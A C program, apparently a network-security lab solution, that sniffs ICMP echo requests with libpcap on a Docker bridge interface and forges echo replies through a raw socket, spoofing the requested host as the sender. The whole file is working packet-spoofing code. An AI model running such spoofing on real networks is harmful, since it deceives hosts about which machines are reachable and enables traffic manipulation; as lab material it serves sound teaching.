#include <pcap.h>
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <unistd.h>

struct ethheader {
    u_char  ether_dhost[6];
    u_char  ether_shost[6];
    u_short ether_type;
};

struct ipheader {
    unsigned char  iph_ihl:4, iph_ver:4;
    unsigned char  iph_tos;
    unsigned short iph_len;
    unsigned short iph_ident;
    unsigned short iph_offset;
    unsigned char  iph_ttl;
    unsigned char  iph_protocol;
    unsigned short iph_chksum;
    struct in_addr iph_sourceip;
    struct in_addr iph_destip;
};

struct icmpheader {
    unsigned char  icmp_type;
    unsigned char  icmp_code;
    unsigned short icmp_chksum;
    unsigned short icmp_id;
    unsigned short icmp_seq;
};

unsigned short checksum(void *b, int len) {
    unsigned short *buf = b;
    unsigned int sum = 0;
    for (; len > 1; len -= 2) sum += *buf++;
    if (len == 1) sum += *(unsigned char *)buf;
    sum = (sum >> 16) + (sum & 0xFFFF);
    sum += (sum >> 16);
    return ~sum;
}

int sd;

void got_packet(u_char *args, const struct pcap_pkthdr *header, const u_char *packet) {
    struct ethheader *eth = (struct ethheader *)packet;
    if (ntohs(eth->ether_type) != 0x0800) return;

    struct ipheader *ip = (struct ipheader *)(packet + sizeof(struct ethheader));
    struct icmpheader *icmp_in = (struct icmpheader *)(packet + sizeof(struct ethheader) + ip->iph_ihl * 4);

    if (ip->iph_protocol != 1 || icmp_in->icmp_type != 8) return;

    printf("Sniffed request: %s -> %s\n", inet_ntoa(ip->iph_sourceip), inet_ntoa(ip->iph_destip));

    char buffer[1024];
    memset(buffer, 0, sizeof(buffer));

    struct ipheader *ipr   = (struct ipheader *)buffer;
    struct icmpheader *icmpr = (struct icmpheader *)(buffer + sizeof(struct ipheader));

    ipr->iph_ver      = 4;
    ipr->iph_ihl      = 5;
    ipr->iph_ttl      = 64;
    ipr->iph_protocol = 1;
    ipr->iph_sourceip = ip->iph_destip;
    ipr->iph_destip   = ip->iph_sourceip;
    ipr->iph_len      = htons(sizeof(struct ipheader) + sizeof(struct icmpheader));

    icmpr->icmp_type   = 0;
    icmpr->icmp_code   = 0;
    icmpr->icmp_id     = icmp_in->icmp_id;
    icmpr->icmp_seq    = icmp_in->icmp_seq;
    icmpr->icmp_chksum = checksum(icmpr, sizeof(struct icmpheader));

    struct sockaddr_in sin;
    memset(&sin, 0, sizeof(sin));
    sin.sin_family = AF_INET;
    sin.sin_addr   = ipr->iph_destip;

    sendto(sd, buffer, ntohs(ipr->iph_len), 0, (struct sockaddr *)&sin, sizeof(sin));
    printf("Spoofed reply sent: %s -> %s\n", inet_ntoa(ipr->iph_sourceip), inet_ntoa(ipr->iph_destip));
}

int main() {
    sd = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (sd < 0) { perror("socket error"); exit(-1); }

    int one = 1;
    setsockopt(sd, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one));

    pcap_t *handle;
    char errbuf[PCAP_ERRBUF_SIZE];
    struct bpf_program fp;
    char filter_exp[] = "icmp";
    bpf_u_int32 net;

    handle = pcap_open_live("br-23203ddf4e1d", BUFSIZ, 1, 1000, errbuf);
    pcap_compile(handle, &fp, filter_exp, 0, net);
    pcap_setfilter(handle, &fp);

    printf("Sniff-and-Spoof ativo...\n");
    pcap_loop(handle, -1, got_packet, NULL);
    pcap_close(handle);
    return 0;
}
